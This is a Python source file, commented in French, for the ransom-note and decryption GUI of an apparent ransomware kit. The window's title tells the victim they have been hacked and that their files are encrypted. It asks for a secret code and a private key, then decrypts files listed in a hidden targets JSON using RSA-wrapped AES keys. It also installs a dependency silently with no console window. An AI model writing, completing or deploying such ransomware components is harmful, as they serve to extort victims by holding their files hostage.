import sys
import subprocess
import os
import json
import hashlib

import customtkinter as ctk
from tkinter import filedialog, messagebox  # messagebox de Tk reste utilisable


# =================== CONFIG ===================

MAGIC = b"MYENC1"
RSA_KEY_LEN = 256
NONCE_LEN = 16
TAG_LEN = 16

JSON_FILES_PATH = r"C:\SilentExecData\targets.json"   
STORED_CODE_HASH = "fb9a97d5393e80300028616a4cd8c97e472b0623fd94acf95b37eda4128559f3"  # hash du code secret (ex: "taha")

# ==============================================


def ensure_pycryptodome():
    try:
        from Crypto.PublicKey import RSA  # noqa
        from Crypto.Cipher import AES     # noqa
        return
    except ImportError:
        pass

    creationflags = 0
    if os.name == "nt":
        creationflags = subprocess.CREATE_NO_WINDOW

    subprocess.check_call(
        [sys.executable, "-m", "pip", "install", "pycryptodome", "--quiet"],
        creationflags=creationflags
    )


def verify_code(code: str) -> bool:
    h = hashlib.sha256(code.encode("utf-8")).hexdigest()  # [web:66][web:76]
    return h == STORED_CODE_HASH


def decrypt_file(enc_path: str, private_key_pem_path: str):
    """Déchiffre un fichier en place (même format que ton code précédent)."""
    ensure_pycryptodome()
    from Crypto.PublicKey import RSA
    from Crypto.Cipher import AES, PKCS1_OAEP

    with open(enc_path, "rb") as f:
        magic = f.read(len(MAGIC))
        if magic != MAGIC:
            raise ValueError(f"{enc_path} n'est pas chiffré ou format inconnu")

        enc_session_key = f.read(RSA_KEY_LEN)
        nonce = f.read(NONCE_LEN)
        tag = f.read(TAG_LEN)
        ciphertext = f.read()

    private_key = RSA.import_key(open(private_key_pem_path, "rb").read())  # [web:1][web:3][web:5]
    cipher_rsa = PKCS1_OAEP.new(private_key)
    session_key = cipher_rsa.decrypt(enc_session_key)

    cipher_aes = AES.new(session_key, AES.MODE_EAX, nonce=nonce)  # [web:21][web:22]
    plaintext = cipher_aes.decrypt(ciphertext)
    cipher_aes.verify(tag)

    with open(enc_path, "wb") as f:
        f.write(plaintext)


def load_files_from_json(json_path: str):
    with open(json_path, "r", encoding="utf-8") as f:
        data = json.load(f)  # [web:176][web:179]
    return data.get("files", [])


class RansomApp(ctk.CTk):
    def __init__(self):
        super().__init__()

        # Fenêtre principale
        self.title("!!! TU AS ÉTÉ PIRATÉ !!!")
        self.geometry("900x500")
        self.resizable(False, False)

        # Mise en page
        self.grid_columnconfigure(0, weight=1)
        self.grid_rowconfigure(0, weight=1)

        main_frame = ctk.CTkFrame(self)
        main_frame.grid(row=0, column=0, sticky="nsew", padx=20, pady=20)

        main_frame.grid_columnconfigure(0, weight=1)

        # Titre
        title_label = ctk.CTkLabel(
            main_frame,
            text="TES FICHIERS SONT CHIFFRÉS",
            font=ctk.CTkFont(size=32, weight="bold"),
            text_color="red",
        )
        title_label.grid(row=0, column=0, pady=(20, 10), sticky="n")

        # Sous-titre
        subtitle = ctk.CTkLabel(
            main_frame,
            text="Entre le CODE SECRET pour les récupérer...",
            font=ctk.CTkFont(size=18),
        )
        subtitle.grid(row=1, column=0, pady=10, sticky="n")

        # Code secret
        self.code_var = ctk.StringVar()
        code_entry = ctk.CTkEntry(
            main_frame,
            textvariable=self.code_var,
            show="*",
            width=300,
            font=ctk.CTkFont(size=18),
        )
        code_entry.grid(row=2, column=0, pady=(10, 5))

        # Info clé privée
        key_info = ctk.CTkLabel(
            main_frame,
            text="Sélectionne la CLÉ PRIVÉE pour débloquer tes fichiers :",
            font=ctk.CTkFont(size=16),
        )
        key_info.grid(row=3, column=0, pady=(20, 5))

        # Zone + bouton pour la clé privée
        self.key_path_var = ctk.StringVar()
        key_frame = ctk.CTkFrame(main_frame)
        key_frame.grid(row=4, column=0, pady=5)

        key_entry = ctk.CTkEntry(
            key_frame,
            textvariable=self.key_path_var,
            width=400,
        )
        key_entry.grid(row=0, column=0, padx=(0, 10))

        browse_key_btn = ctk.CTkButton(
            key_frame,
            text="Parcourir...",
            command=self.browse_key,
            width=120,
        )
        browse_key_btn.grid(row=0, column=1)

        # Bouton déchiffrer (gros)
        decrypt_btn = ctk.CTkButton(
            main_frame,
            text="DÉCHIFFRER MES FICHIERS",
            command=self.on_decrypt,
            width=300,
            height=50,
            fg_color="red",
            hover_color="#aa0000",
            font=ctk.CTkFont(size=20, weight="bold"),
        )
        decrypt_btn.grid(row=5, column=0, pady=(40, 10))

        # Label d'état
        self.status_label = ctk.CTkLabel(
            main_frame,
            text="",
            font=ctk.CTkFont(size=14),
            text_color="orange",
        )
        self.status_label.grid(row=6, column=0, pady=(10, 10))

    def browse_key(self):
        path = filedialog.askopenfilename(
            title="Sélectionner la clé privée",
            filetypes=(("Fichiers PEM", "*.pem"), ("Tous les fichiers", "*.*")),
        )
        if path:
            self.key_path_var.set(path)

    def on_decrypt(self):
        # Vérifier code secret
        code = self.code_var.get().strip()
        if not verify_code(code):
            messagebox.showerror("Erreur", "Code secret incorrect. Tes fichiers restent chiffrés.")
            return

        # Vérifier clé privée
        key_path = self.key_path_var.get().strip()
        if not key_path or not os.path.isfile(key_path):
            messagebox.showerror("Erreur", "Clé privée invalide.")
            return

        # Charger la liste des fichiers depuis le JSON
        try:
            files = load_files_from_json(JSON_FILES_PATH)
        except Exception as e:
            messagebox.showerror("Erreur", f"Impossible de lire {JSON_FILES_PATH} : {e}")
            return

        if not files:
            messagebox.showerror("Erreur", "Aucun fichier à déchiffrer dans le JSON.")
            return

        # Déchiffrer chaque fichier
        ok = 0
        errors = []
        for path in files:
            try:
                decrypt_file(path, key_path)
                ok += 1
            except Exception as e:
                errors.append(f"{path} : {e}")

        if ok > 0:
            messagebox.showinfo("Succès", f"{ok} fichier(s) déchiffré(s) avec succès.")
        if errors:
            self.status_label.configure(
                text="Certains fichiers n'ont pas pu être déchiffrés.\n" + "\n".join(errors[:3])
            )


def main():
    # thème moderne
    ctk.set_appearance_mode("dark")
    ctk.set_default_color_theme("dark-blue")  # [web:165][web:172]

    app = RansomApp()
    app.mainloop()


if __name__ == "__main__":
    main()
